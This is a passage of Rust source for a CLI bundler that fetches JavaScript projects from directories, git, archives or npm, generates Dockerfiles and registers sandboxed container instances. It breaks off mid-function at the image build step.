#![allow(unused_parens)]

use std::env;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::collections::HashMap;
use webergency_stack_core::codec::{ConfigValue, ToJson, FromJson};
use webergency_stack_core::storage::s3::S3Client;

#[derive(Debug, Clone, Default)]
struct PackageJson
{
    name        : Option<String>,
    version     : Option<String>,
    main        : Option<String>,
    container   : Option<ContainerConfig>,
    scripts     : Option<HashMap<String, String>>
}

impl ToJson for PackageJson {
    fn to_json(&self) -> ConfigValue {
        webergency_stack_core::json!({
            "name": self.name,
            "version": self.version,
            "main": self.main,
            "container": self.container,
            "scripts": self.scripts
        })
    }
}

impl FromJson for PackageJson {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        Ok(Self {
            name: val.get_as_opt("name")?,
            version: val.get_as_opt("version")?,
            main: val.get_as_opt("main")?,
            container: val.get_as_opt("container")?,
            scripts: val.get_as_opt("scripts")?,
        })
    }
}

#[derive(Debug, Clone, Default)]
struct VpnConfig
{
    interface   : Option<String>,
    allowed_ips : Option<Vec<String>>,
    ips         : Option<Vec<String>>
}

impl ToJson for VpnConfig {
    fn to_json(&self) -> ConfigValue {
        webergency_stack_core::json!({
            "interface": self.interface,
            "allowedIps": self.allowed_ips,
            "ips": self.ips
        })
    }
}

impl FromJson for VpnConfig {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        let allowed_ips = val.get_as_opt("allowedIPs")?.or_else(|| val.get_as_opt("allowedIps").ok().flatten());
        Ok(Self {
            interface: val.get_as_opt("interface")?,
            allowed_ips,
            ips: val.get_as_opt("ips")?,
        })
    }
}

#[derive(Debug, Clone)]
struct VpnSandboxConfig
{
    interface   : String,
    allowed_ips : Vec<String>
}

impl ToJson for VpnSandboxConfig {
    fn to_json(&self) -> ConfigValue {
        webergency_stack_core::json!({
            "interface": self.interface,
            "allowedIPs": self.allowed_ips
        })
    }
}

impl FromJson for VpnSandboxConfig {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        Ok(Self {
            interface: val.get_as("interface")?,
            allowed_ips: val.get_as_or("allowedIPs", val.get_as_or("allowed_ips", Vec::new())),
        })
    }
}

#[derive(Debug, Clone, Default)]
struct ContainerConfig
{
    runtime         : Option<String>,
    web_build_dir   : Option<String>,
    allowed_domains : Option<Vec<String>>,
    domains         : Option<Vec<String>>,
    allowed_ips     : Option<Vec<String>>,
    ips             : Option<Vec<String>>,
    ports           : Option<HashMap<String, String>>,
    image           : Option<String>,
    command         : Option<ConfigValue>,
    entrypoint      : Option<ConfigValue>,
    vpn             : Option<VpnConfig>
}

impl ToJson for ContainerConfig {
    fn to_json(&self) -> ConfigValue {
        webergency_stack_core::json!({
            "runtime": self.runtime,
            "webBuildDir": self.web_build_dir,
            "allowedDomains": self.allowed_domains,
            "domains": self.domains,
            "allowedIPs": self.allowed_ips,
            "ips": self.ips,
            "ports": self.ports,
            "image": self.image,
            "command": self.command,
            "entrypoint": self.entrypoint,
            "vpn": self.vpn
        })
    }
}

impl FromJson for ContainerConfig {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        let allowed_ips = val.get_as_opt("allowedIPs")?.or_else(|| val.get_as_opt("allowedIps").ok().flatten());
        let allowed_domains = val.get_as_opt("allowedDomains")?.or_else(|| val.get_as_opt("allowed_domains").ok().flatten());
        let web_build_dir = val.get_as_opt("webBuildDir")?.or_else(|| val.get_as_opt("web_build_dir").ok().flatten());

        let ports = if let Some(ports_val) = val.get_flexible("ports") {
            if let Some(obj) = ports_val.as_object() {
                let mut pmap = HashMap::new();
                for (k, v) in obj {
                    if let Some(s) = json_value_as_string(v) {
                        pmap.insert(k.clone(), s);
                    }
                }
                Some(pmap)
            } else {
                None
            }
        } else {
            None
        };

        Ok(Self {
            runtime: val.get_as_opt("runtime")?,
            web_build_dir,
            allowed_domains,
            domains: val.get_as_opt("domains")?,
            allowed_ips,
            ips: val.get_as_opt("ips")?,
            ports,
            image: val.get_as_opt("image")?,
            command: val.get_flexible("command").cloned(),
            entrypoint: val.get_flexible("entrypoint").cloned(),
            vpn: val.get_as_opt("vpn")?,
        })
    }
}

fn json_value_as_string( v: &ConfigValue ) -> Option<String>
{
    if let Some( s ) = v.as_str() { return Some( s.to_string() ); }
    if let Some( n ) = v.as_i64() { return Some( n.to_string() ); }
    if let Some( n ) = v.as_u64() { return Some( n.to_string() ); }
    if let Some( n ) = v.as_f64()
    {
        if n.fract() == 0.0 { return Some( ( n as i64 ).to_string() ); }
        return Some( n.to_string() );
    }
    None
}

fn parse_container_config_from_manifest( parsed: &ConfigValue, source: &str ) -> Result<ContainerConfig, String>
{
    let cfg_val = parsed.get( "container" ).unwrap_or( parsed );
    ContainerConfig::from_json( cfg_val )
        .map_err( |e| format!( "Error interpreting container config in {}: {}", source, e ) )
}

#[derive(Debug)]
#[allow(dead_code)]
struct SandboxConfig
{
    id          : String,
    name        : String,
    package     : Option<String>,
    version     : String,
    image       : String,
    command     : Vec<String>,
    domains     : Vec<String>,
    ips         : Vec<String>,
    ports       : HashMap<String, String>,
    vpn         : Option<VpnSandboxConfig>,
    sandbox_id  : u32,
}

impl ToJson for SandboxConfig {
    fn to_json(&self) -> ConfigValue {
        let mut map = std::collections::BTreeMap::new();
        map.insert("id".to_string(), self.id.to_json());
        map.insert("name".to_string(), self.name.to_json());
        if let Some(ref p) = self.package { map.insert("package".to_string(), p.to_json()); }
        map.insert("version".to_string(), self.version.to_json());
        map.insert("image".to_string(), self.image.to_json());
        map.insert("command".to_string(), self.command.to_json());
        map.insert("domains".to_string(), self.domains.to_json());
        map.insert("ips".to_string(), self.ips.to_json());
        if !self.ports.is_empty() { map.insert("ports".to_string(), self.ports.to_json()); }
        if let Some(ref v) = self.vpn { map.insert("vpn".to_string(), v.to_json()); }
        map.insert("sandboxId".to_string(), self.sandbox_id.to_json());
        ConfigValue::Object(map)
    }
}

#[derive(Debug, Clone)]
struct NpmRegistryConfig
{
    url     : String,
    token   : Option<String>
}

impl FromJson for NpmRegistryConfig {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        Ok(Self {
            url: val.get_as("url")?,
            token: val.get_as_opt("token")?,
        })
    }
}

#[derive(Debug, Clone)]
struct NpmConfig
{
    registries      : Option<HashMap<String, NpmRegistryConfig>>,
    organizations   : Option<HashMap<String, String>>,
}

impl FromJson for NpmConfig {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        Ok(Self {
            registries: val.get_as_opt("registries")?,
            organizations: val.get_as_opt("organizations")?,
        })
    }
}

#[derive(Debug, Clone)]
struct S3Config
{
    endpoint            : String,
    bucket              : String,
    region              : String,
    access_key_id       : String,
    secret_access_key   : String
}

impl FromJson for S3Config {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        Ok(Self {
            endpoint: val.get_as("endpoint")?,
            bucket: val.get_as("bucket")?,
            region: val.get_as("region")?,
            access_key_id: val.get_as_or("accessKeyId", val.get_as_or("access_key_id", String::new())),
            secret_access_key: val.get_as_or("secretAccessKey", val.get_as_or("secret_access_key", String::new())),
        })
    }
}

#[derive(Debug, Clone)]
struct SftpConfig
{
    host        : String,
    port        : Option<u16>,
    username    : String,
    password    : Option<String>,
    path        : Option<String>
}

impl FromJson for SftpConfig {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        Ok(Self {
            host: val.get_as("host")?,
            port: val.get_as_opt("port")?,
            username: val.get_as("username")?,
            password: val.get_as_opt("password")?,
            path: val.get_as_opt("path")?,
        })
    }
}

#[derive(Debug, Clone)]
struct HttpConfig
{
    url     : String,
    method  : Option<String>,
    headers : Option<HashMap<String, String>>
}

impl FromJson for HttpConfig {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        Ok(Self {
            url: val.get_as("url")?,
            method: val.get_as_opt("method")?,
            headers: val.get_as_opt("headers")?,
        })
    }
}

#[derive(Debug, Clone)]
enum StorageTarget
{
    S3( S3Config ),
    Sftp( SftpConfig ),
    Http( HttpConfig )
}

impl FromJson for StorageTarget {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        let t = val.get_as_or("type", String::new()).to_lowercase();
        match t.as_str() {
            "s3" => S3Config::from_json(val).map(StorageTarget::S3),
            "sftp" => SftpConfig::from_json(val).map(StorageTarget::Sftp),
            "http" => HttpConfig::from_json(val).map(StorageTarget::Http),
            other => Err(format!("Unknown storage target type: {}", other).into()),
        }
    }
}

#[derive(Debug, Clone)]
struct AetherConfig
{
    npm                 : Option<NpmConfig>,
    storage             : Option<HashMap<String, StorageTarget>>
}

impl FromJson for AetherConfig {
    fn from_json(val: &ConfigValue) -> Result<Self, webergency_stack_core::error::CodecError> {
        Ok(Self {
            npm: val.get_as_opt("npm")?,
            storage: val.get_as_opt("storage")?,
        })
    }
}

fn build_cli_app() -> webergency_stack_core::cli::CliApp
{
    use webergency_stack_core::cli::{ArgSpec, CliApp, CommandSpec, FlagSpec};

    CliApp::new(
        "aether-bundler",
        "Aether Bundler",
        env!( "CARGO_PKG_VERSION" ),
        "Package Aether Pod Applications & Build Container Images",
    )
    .with_global_flag( FlagSpec::value(
        None,
        "name",
        "name",
        "Name of the pod instance folder and config (mandatory)",
    ) )
    .with_global_flag( FlagSpec::value(
        None,
        "id",
        "id",
        "Explicit instance ID (auto-generated if omitted)",
    ) )
    .with_global_flag( FlagSpec::value(
        None,
        "instances-path",
        "path",
        "Override the default destination folder for the instance",
    ) )
    .with_global_flag( FlagSpec::value(
        None,
        "image-name",
        "name",
        "Override the tag of the built container image",
    ) )
    .with_global_flag( FlagSpec::value(
        None,
        "upload",
        "target",
        "Upload the bundled pod package to the specified storage target",
    ) )
    .with_global_flag( FlagSpec::boolean(
        None,
        "overwrite",
        "Overwrite existing Dockerfile if it exists (never overwrites aether.docker)",
    ) )
    .with_global_flag( FlagSpec::boolean(
        None,
        "export-image",
        "Export and include the container image tarball in the upload bundle",
    ) )
    .with_global_flag( FlagSpec::boolean(
        None,
        "no-build",
        "Skip compiling the container image locally",
    ) )
    .with_global_flag( FlagSpec::boolean(
        None,
        "keep-tmp",
        "Keep temporary build directory on exit (for debugging remote sources)",
    ) )
    .with_command(
        CommandSpec::new(
            "bundle",
            "Bundle a project directory, git URL, archive, or npm package into an Aether instance",
        )
        .with_category( "Packaging" )
        .with_description(
            "Reads aether.yaml / package.json container config, auto-detects the JavaScript runtime (Node.js, Bun, or Deno), generates or uses aether.docker / Dockerfile, builds the container image, and writes the instance config.",
        )
        .with_arg( ArgSpec::optional(
            "source",
            "Project directory, git URL, archive URL, or npm package spec (defaults to '.')",
        ) )
        .with_example( "aether-bundler . --name my-service" )
        .with_example( "aether-bundler @scope/pkg@1.2.0 --name my-service --instances-path /var/lib/aether/instances" ),
    )
    .with_command(
        CommandSpec::new(
            "completions",
            "Generate shell completion script (bash, zsh, fish)",
        )
        .with_category( "Utilities" )
        .with_arg( ArgSpec::required( "shell", "Target shell (bash, zsh, fish)" ) ),
    )
}

fn show_help()
{
    print!( "{}", build_cli_app().render_general_help() );
}

/// Prefer package-authored `aether.docker`, then `Dockerfile`.
fn resolve_dockerfile_path( dir: &Path ) -> PathBuf
{
    let aether_docker = dir.join( "aether.docker" );

    if( aether_docker.exists() )
    {
        return aether_docker;
    }

    dir.join( "Dockerfile" )
}

fn find_package_json_dir( root: &Path ) -> Option<PathBuf>
{
    if root.join( "aether.yaml" ).exists() || root.join( "aether.yml" ).exists() || root.join( "package.json" ).exists()
    {
        return Some( root.to_path_buf() );
    }

    if let Ok( entries ) = fs::read_dir( root )
    {
        for entry in entries.flatten()
        {
            let path = entry.path();

            if path.is_dir()
                && (path.join( "aether.yaml" ).exists() || path.join( "aether.yml" ).exists() || path.join( "package.json" ).exists())
                {
                    return Some( path );
                }
        }
    }

    None
}

fn find_instances_dir() -> Option<PathBuf>
{
    let current = env::current_dir().ok()?;
    let path1 = current.join( "sandbox" ).join( "instances" );

    if( path1.exists() ){ return Some( path1 ) }

    let path2 = current.join( ".." ).join( "sandbox" ).join( "instances" );

    if( path2.exists() ){ return Some( path2 ) }

    let path3 = current.join( ".." ).join( ".." ).join( "sandbox" ).join( "instances" );

    if( path3.exists() ){ return Some( path3 ) }

    None
}

fn load_aether_config() -> Option<AetherConfig>
{
    let system_path = PathBuf::from( "/etc/aether/aether.yml" );
    if( system_path.exists() )
        && let Ok( content ) = fs::read_to_string( &system_path )
            && let Ok( config ) = aether_common::system::yaml::from_yaml_str( &content )
            {
                return Some( config );
            }

    if let Ok( current ) = env::current_dir()
    {
        let mut path = current.clone();

        loop
        {
            let config_path = path.join( ".aether" );

            if( config_path.exists() )
                && let Ok( content ) = fs::read_to_string( &config_path )
                    && let Ok( config ) = aether_common::system::yaml::from_yaml_str( &content )
                    {
                        return Some( config );
                    }

            if( !path.pop() )
            {
                break;
            }
        }
    }

    if let Ok( home ) = env::var( "HOME" )
    {
        let path = PathBuf::from( home ).join( ".aether" );

        if( path.exists() )
            && let Ok( content ) = fs::read_to_string( &path )
                && let Ok( config ) = aether_common::system::yaml::from_yaml_str( &content )
                {
                    return Some( config );
                }
    }

    None
}

fn generate_npmrc_content( scope: &str, reg: &NpmRegistryConfig ) -> String
{
    let mut content = String::new();

    if( scope == "default" )
    {
        content.push_str( &format!( "registry={}\n", reg.url ));
    }
    else
    {
        content.push_str( &format!( "{}:registry={}\n", scope, reg.url ));
    }

    if let Some( ref token ) = reg.token
    {
        let host_part = if let Some( start ) = reg.url.find( "://" )
        {
            &reg.url[start + 3..]
        }
        else
        {
            &reg.url
        };

        let host_clean = host_part.trim_end_matches( '/' );
        content.push_str( &format!( "//{}/:_authToken={}\n", host_clean, token ));
    }

    content
}

fn run_bundler( args: &[String], temp_dir_to_clean: &mut Option<PathBuf> ) -> Result<(), String>
{
    let parsed = webergency_stack_core::cli::CliArgs::parse_from_index(
        args,
        1,
        &["overwrite", "export-image", "no-build", "keep-tmp"],
    );

    let overwrite = parsed.has_flag( "overwrite" );
    let export_image = parsed.has_flag( "export-image" );
    let no_build = parsed.has_flag( "no-build" );

    if parsed.has_flag( "upload" ) && parsed.flag( "upload" ).is_none()
    {
        return Err( "Missing value for --upload flag".to_string() );
    }
    let upload_target = parsed.flag( "upload" ).map( |s| s.to_string() );

    if parsed.has_flag( "instances-path" ) && parsed.flag( "instances-path" ).is_none()
    {
        return Err( "Missing value for --instances-path flag".to_string() );
    }
    let instances_path_override = parsed.flag( "instances-path" ).map( PathBuf::from );

    if parsed.has_flag( "name" ) && parsed.flag( "name" ).is_none()
    {
        return Err( "Missing value for --name flag".to_string() );
    }
    let name_override = parsed
        .flag( "name" )
        .or_else( || parsed.flag( "instance-name" ) )
        .map( |s| s.to_string() );

    if name_override.is_none()
    {
        return Err( "Error: --name is a mandatory argument. Please specify a name for this pod instance.".to_string() );
    }

    if parsed.has_flag( "id" ) && parsed.flag( "id" ).is_none()
    {
        return Err( "Missing value for --id flag".to_string() );
    }
    let id_override = parsed.flag( "id" ).map( |s| s.to_string() );

    if parsed.has_flag( "image-name" ) && parsed.flag( "image-name" ).is_none()
    {
        return Err( "Missing value for --image-name flag".to_string() );
    }
    let image_name_override = parsed.flag( "image-name" ).map( |s| s.to_string() );

    let aether_config = load_aether_config();

    let source = match parsed.positional( 0 ) {
        Some( "bundle" ) => parsed.positional( 1 ).unwrap_or( "." ),
        Some( s ) => s,
        None => ".",
    };

    let target_dir;

    if( source.starts_with( "/" ) || source.starts_with( "./" ) || source.starts_with( "../" ) || source == "." )
    {
        target_dir = PathBuf::from( source );
    }
    else
    {
        let unique_id = std::time::SystemTime::now()
            .duration_since( std::time::UNIX_EPOCH )
            .unwrap_or_default()
            .as_nanos();

        let tmp_path = std::env::temp_dir().join( format!( "aether-build-{}", unique_id ));

        if( fs::create_dir_all( &tmp_path ).is_err() )
        {
            return Err( "Failed to create temporary build directory".to_string() );
        }

        *temp_dir_to_clean = Some( tmp_path.clone() );

        if( source.ends_with( ".git" ))
        {
            println!( "Cloning git repository: {}...", source );

            let status = Command::new( "git" )
                .arg( "clone" )
                .arg( source )
                .arg( &tmp_path )
                .status();

            if( status.map( |s| !s.success() ).unwrap_or( true ))
            {
                return Err( "Failed to clone git repository".to_string() );
            }

            target_dir = tmp_path;
        }
        else if( source.ends_with( ".tar.gz" ) || source.ends_with( ".tgz" ) || source.ends_with( ".zip" ))
        {
            println!( "Downloading remote archive: {}...", source );

            let archive_name = if( source.ends_with( ".zip" )){ "archive.zip" } else { "archive.tgz" };
            let archive_path = tmp_path.join( archive_name );

            let status = Command::new( "curl" )
                .arg( "-L" )
                .arg( source )
                .arg( "-o" )
                .arg( &archive_path )
                .status();

            if( status.map( |s| !s.success() ).unwrap_or( true ))
            {
                return Err( "Failed to download remote archive".to_string() );
            }

            if( source.ends_with( ".zip" ))
            {
                let unzip_status = Command::new( "unzip" )
                    .arg( &archive_path )
                    .arg( "-d" )
                    .arg( &tmp_path )
                    .status();

                if( unzip_status.map( |s| !s.success() ).unwrap_or( true ))
                {
                    return Err( "Failed to extract zip archive".to_string() );
                }
            }
            else
            {
                let tar_status = Command::new( "tar" )
                    .arg( "-xzf" )
                    .arg( &archive_path )
                    .arg( "-C" )
                    .arg( &tmp_path )
                    .status();

                if( tar_status.map( |s| !s.success() ).unwrap_or( true ))
                {
                    return Err( "Failed to extract tar archive".to_string() );
                }
            }

            let _ = fs::remove_file( &archive_path );

            target_dir = match( find_package_json_dir( &tmp_path ))
            {
                Some( d ) => d,
                None => {
                    return Err( "Could not locate package.json in downloaded archive".to_string() );
                }
            };
        }
        else
        {
            let mut npm_target_registry = None;
            let mut npm_scope = "default".to_string();

            if let Some( ref config ) = aether_config
                && let Some( ref npm_config ) = config.npm
                    && let (Some(registries), Some(orgs)) = (&npm_config.registries, &npm_config.organizations)
                    {
                        if( source.starts_with( '@' ))
                            && let Some( slash ) = source.find( '/' )
                            {
                                npm_scope = source[..slash].to_string();
                            }

                        let lookup_key = npm_scope.strip_prefix('@').unwrap_or( &npm_scope );
                        let registry_name = orgs.get( lookup_key ).or_else( || orgs.get( "default" ));
                        if let Some( reg_name ) = registry_name
                        {
                            npm_target_registry = registries.get( reg_name ).cloned();
                        }
                    }

            if let Some( ref reg ) = npm_target_registry
            {
                let npmrc_content = generate_npmrc_content( &npm_scope, reg );
                let npmrc_path = tmp_path.join( ".npmrc" );
                println!( "Injecting temporary auth settings into .npmrc for scope: {}...", npm_scope );

                if( fs::write( &npmrc_path, npmrc_content ).is_err() )
                {
                    println!( "Warning: Failed to write temporary .npmrc file." );
                }
            }

            println!( "Fetching NPM package: {}...", source );

            let pack_status = Command::new( "npm" )
                .arg( "pack" )
                .arg( source )
                .current_dir( &tmp_path )
                .status();

            if( pack_status.map( |s| !s.success() ).unwrap_or( true ))
            {
                return Err( "Failed to download npm package".to_string() );
            }

            let mut tgz_path = None;

            if let Ok( entries ) = fs::read_dir( &tmp_path )
            {
                for entry in entries.flatten()
                {
                    let path = entry.path();

                    if( path.is_file() && path.extension().map( |e| e == "tgz" ).unwrap_or( false ))
                    {
                        tgz_path = Some( path );

                        break;
                    }
                }
            }

            if( tgz_path.is_none() )
            {
                return Err( "Failed to locate packed npm archive".to_string() );
            }

            let archive_path = tgz_path.unwrap();

            let tar_status = Command::new( "tar" )
                .arg( "-xzf" )
                .arg( &archive_path )
                .arg( "-C" )
                .arg( &tmp_path )
                .status();

            if( tar_status.map( |s| !s.success() ).unwrap_or( true ))
            {
                return Err( "Failed to extract npm package archive".to_string() );
            }

            let _ = fs::remove_file( &archive_path );

            let package_dir = tmp_path.join( "package" );

            target_dir = if( package_dir.exists() ){ package_dir } else { tmp_path };
        }
    }

    if( !target_dir.exists() )
    {
        return Err( format!( "Target directory \"{}\" does not exist", target_dir.display() ));
    }

    let yaml_yaml = target_dir.join( "aether.yaml" );
    let yaml_yml = target_dir.join( "aether.yml" );
    let pkg_path = target_dir.join( "package.json" );

    let (project_name, project_version, container_cfg, pkg_opt) = if yaml_yaml.exists() || yaml_yml.exists() {
        let ypath = if yaml_yaml.exists() { yaml_yaml.clone() } else { yaml_yml.clone() };
        println!( "\x1b[34mReading configuration from: {}...\x1b[0m", ypath.display() );
        let content = fs::read_to_string( &ypath ).map_err( |e| format!( "Error reading {}: {}", ypath.display(), e ) )?;
        let parsed: ConfigValue = aether_common::system::yaml::from_yaml_str( &content ).map_err( |e| format!( "Error parsing {}: {}", ypath.display(), e ) )?;

        let dir_name = target_dir.file_name().map( |n| n.to_string_lossy().to_string() ).unwrap_or_else( || "unknown".to_string() );
        let name = parsed.get("name").and_then(|v| v.as_str()).map(|s| s.to_string()).or_else(|| parsed.get("id").and_then(|v| v.as_str()).map(|s| s.to_string())).unwrap_or(dir_name);
        let version = parsed.get("version").and_then(|v| v.as_str()).unwrap_or("1.0.0").to_string();

        let cfg = parse_container_config_from_manifest( &parsed, &ypath.display().to_string() )?;

        let pkg = if pkg_path.exists() {
            fs::read_to_string(&pkg_path).ok().and_then(|c| webergency_stack_core::codec::json::from_str::<PackageJson>(&c).ok())
        } else {
            None
        };

        (name, version, Some(cfg), pkg)
    } else if pkg_path.exists() {
        println!( "\x1b[34mReading configuration from: {}...\x1b[0m", pkg_path.display() );
        let content = fs::read_to_string( &pkg_path ).map_err( |e| format!( "Error reading package.json: {}", e ) )?;
        let pkg: PackageJson = webergency_stack_core::codec::json::from_str( &content ).map_err( |e| format!( "Error parsing package.json: {}", e ) )?;
        let dir_name = target_dir.file_name().map( |n| n.to_string_lossy().to_string() ).unwrap_or_else( || "unknown".to_string() );
        let name = pkg.name.clone().unwrap_or(dir_name);
        let version = pkg.version.clone().unwrap_or_else(|| "1.0.0".to_string());
        let container = pkg.container.clone();
        (name, version, container, Some(pkg))
    } else {
        return Err( format!( "Neither aether.yaml nor package.json found in \"{}\"", target_dir.display() ));
    };

    let runtime = container_cfg.as_ref().and_then( |c| c.runtime.clone() );

    let runtime_str = if let Some( rt ) = runtime
    {
        println!( "\x1b[33mRuntime specified:\x1b[0m {}", rt.to_uppercase() );
        rt
    }
    else
    {
        let detected = if( target_dir.join( "bun.lockb" ).exists() || target_dir.join( "bun.lock" ).exists() )
        {
            "bun".to_string()
        }
        else if( target_dir.join( "deno.json" ).exists() || target_dir.join( "import_map.json" ).exists() )
        {
            "deno".to_string()
        }
        else
        {
            "node".to_string()
        };

        println!( "\x1b[33mAuto-detected runtime:\x1b[0m {}", detected.to_uppercase() );
        detected
    };
    let main_file = pkg_opt.as_ref().and_then( |p| p.main.clone() ).unwrap_or_else( || "index.js".to_string() );

    let pkg_name = project_name.clone();
    let pkg_version = project_version.clone();
    let build_dir = container_cfg.as_ref().and_then(|c| c.web_build_dir.clone()).unwrap_or_else(|| "dist".to_string());
    let has_build_script = pkg_opt.as_ref().and_then( |p| p.scripts.as_ref() ).map( |s| s.contains_key( "build" ) ).unwrap_or( false );
    let is_bun = target_dir.join("bun.lockb").exists() || target_dir.join("bun.lock").exists();

    let (default_command, dockerfile_content) = build_dockerfile_and_default_command(
        &runtime_str,
        &pkg_name,
        &pkg_version,
        &main_file,
        &build_dir,
        has_build_script,
        is_bun,
    )?;

    let allowed_domains = container_cfg
        .as_ref()
        .and_then( |c| c.allowed_domains.clone().or_else( || c.domains.clone() ))
        .unwrap_or_default();

    let allowed_ips = container_cfg
        .as_ref()
        .and_then( |c| c.allowed_ips.clone().or_else( || c.ips.clone() ))
        .unwrap_or_default();

    let ports = container_cfg
        .as_ref()
        .and_then( |c| c.ports.clone() )
        .unwrap_or_default();

    let vpn = container_cfg
        .as_ref()
        .and_then( |c| c.vpn.as_ref().map( |v| {
            let interface = v.interface.clone().unwrap_or_else( || "wg0".to_string() );
            let allowed_ips = v.allowed_ips.clone().or_else( || v.ips.clone() ).unwrap_or_default();
            VpnSandboxConfig {
                interface,
                allowed_ips,
            }
        }));

    let image = if let Some(ref img) = image_name_override {
        img.clone()
    } else {
        container_cfg
            .as_ref()
            .and_then( |c| c.image.clone() )
            .unwrap_or_else( || format!( "aether-{}:latest", project_name ))
    };

    let command_val = container_cfg
        .as_ref()
        .and_then( |c| c.command.clone().or_else( || c.entrypoint.clone() ));

    let command = match( command_val )
    {
        Some( ConfigValue::Array( arr )) => {
            arr.iter().map( |v| v.as_str().unwrap_or( "" ).to_string() ).collect()
        }
        Some( ConfigValue::String( s )) => {
            s.split_whitespace().map( |part| part.to_string() ).collect()
        }
        _ => default_command
    };

    let mut instance_name = name_override.unwrap_or_else( || project_name.clone() );
    instance_name = instance_name.replace("/", "-");

    let instance_id = id_override.unwrap_or_else( aether_common::system::generate_instance_id );
    aether_common::system::validate_safe_identifier( &instance_id )?;

    let instances_dir = if let Some(ref path) = instances_path_override {
        path.join( &instance_id )
    } else {
        match( find_instances_dir() )
        {
            Some( dir ) => dir.join( &instance_id ),
            None => {
                let mut d = target_dir.clone();
                d.pop();
                d.pop();
                d.push( "instances" );
                d.push( &instance_id );
                d
            }
        }
    };

    println!( "\x1b[34mOutput instance folder: {}...\x1b[0m", instances_dir.display() );

    if( !instances_dir.exists() )
    {
        let _ = fs::create_dir_all( &instances_dir );
    }

    let storage_dir = instances_dir.join( "storage" );
    if !storage_dir.exists() {
        let _ = fs::create_dir_all( &storage_dir );
    }

    let dest_env_enc = instances_dir.join( ".env.enc" );
    if !dest_env_enc.exists() {
        let src_template = target_dir.join( ".env.template" );
        let src_example = target_dir.join( ".env.example" );
        let raw_content = if src_example.exists() {
            println!( "\x1b[32mPopulating encrypted secrets from example: {}...\x1b[0m", src_example.display() );
            fs::read_to_string( &src_example ).unwrap_or_default()
        } else if src_template.exists() {
            println!( "\x1b[32mPopulating encrypted secrets from template: {}...\x1b[0m", src_template.display() );
            fs::read_to_string( &src_template ).unwrap_or_default()
        } else {
            println!( "\x1b[32mInitializing empty encrypted secrets file...\x1b[0m" );
            String::new()
        };
        let vars = aether_common::system::crypto::parse_env_str( &raw_content );
        let _ = aether_common::system::crypto::save_env_to_dir( &instances_dir, &vars );
    }

    let dest_example = instances_dir.join( ".env.example" );
    let src_example = target_dir.join( ".env.example" );
    let src_template = target_dir.join( ".env.template" );
    if src_example.exists() {
        let _ = fs::copy( &src_example, &dest_example );
    } else if src_template.exists() {
        let _ = fs::copy( &src_template, &dest_example );
    }

    let dest_yaml1 = instances_dir.join("aether.yaml");
    let src_yaml1 = target_dir.join("aether.yaml");
    if src_yaml1.exists() {
        let _ = fs::copy(&src_yaml1, &dest_yaml1);
    }
    let dest_yaml2 = instances_dir.join("aether.yml");
    let src_yaml2 = target_dir.join("aether.yml");
    if src_yaml2.exists() {
        let _ = fs::copy(&src_yaml2, &dest_yaml2);
    }

    let dest_pkg = instances_dir.join("package.json");
    let src_pkg = target_dir.join("package.json");
    if src_pkg.exists() {
        let _ = fs::copy(&src_pkg, &dest_pkg);
    }

    let dest_aether_docker = instances_dir.join( "aether.docker" );
    let src_aether_docker = target_dir.join( "aether.docker" );

    if( src_aether_docker.exists() )
    {
        let _ = fs::copy( &src_aether_docker, &dest_aether_docker );
    }

    let dockerfile_path = resolve_dockerfile_path( &target_dir );
    let using_aether_docker = dockerfile_path.file_name()
        .and_then( |n| n.to_str() )
        .map( |n| n == "aether.docker" )
        .unwrap_or( false );

    if( !no_build )
    {
        if( using_aether_docker )
        {
            println!( "\x1b[90mUsing package aether.docker (custom image definition).\x1b[0m" );
        }
        else if( dockerfile_path.exists() && !overwrite )
        {
            println!( "\x1b[90mDockerfile already exists. Skipping creation. Use --overwrite to replace.\x1b[0m" );
        }
        else
        {
            println!( "\x1b[32mGenerating Dockerfile...\x1b[0m" );

            if( fs::write( &dockerfile_path, dockerfile_content ).is_err() )
            {
                return Err( "Error writing Dockerfile".to_string() );
            }
        }
    }

    // Locate and update the main instances.json file directly
    let registry_path = if let Some(parent) = instances_dir.parent() {
        if let Some(grandparent) = parent.parent() {
            grandparent.join("instances.json")
        } else {
            parent.join("instances.json")
        }
    } else {
        instances_dir.join("instances.json")
    };

    let mut registry: ConfigValue = if registry_path.exists() {
        match fs::read_to_string(&registry_path) {
            Ok(content) => webergency_stack_core::codec::json::from_str(&content).unwrap_or_else(|_| webergency_stack_core::json!({})),
            Err(_) => webergency_stack_core::json!({}),
        }
    } else {
        webergency_stack_core::json!({})
    };

    if !registry.is_object() {
        registry = webergency_stack_core::json!({});
    }

    let existing_sandbox_id = registry.get(&instance_id)
        .and_then(|entry| entry.get("sandbox"))
        .and_then(|sb| sb.get("id"))
        .and_then(|id| id.as_u64())
        .unwrap_or(0);

    let sandbox_json = webergency_stack_core::json!({
        "id": existing_sandbox_id,
        "command": command,
        "allowedDomains": allowed_domains,
        "allowedIPs": allowed_ips,
        "ports": ports,
        "vpn": vpn,
    });

    if let Some(entry) = registry.get_mut(&instance_id) {
        if let Some(obj) = entry.as_object_mut() {
            obj.insert("sandbox".to_string(), sandbox_json);
        }
    } else {
        let new_entry = webergency_stack_core::json!({
            "name": instance_name,
            "package": project_name,
            "version": "latest",
            "enabled": true,
            "events": {
                "created": webergency_stack_core::rt::time::UtcDateTime::now().to_rfc3339(),
                "updated": webergency_stack_core::rt::time::UtcDateTime::now().to_rfc3339(),
            },
            "sandbox": sandbox_json,
        });
        registry.as_object_mut().unwrap().insert(instance_id.clone(), new_entry);
    }

    let registry_content = webergency_stack_core::codec::json::to_string_pretty(&registry);
    let _ = fs::write(&registry_path, registry_content);

    println!( "\x1b[34mBuilding container image: {}...\x1b[0m", image );

    let mut build_tool = String::new();

    if( !no_build )
    {
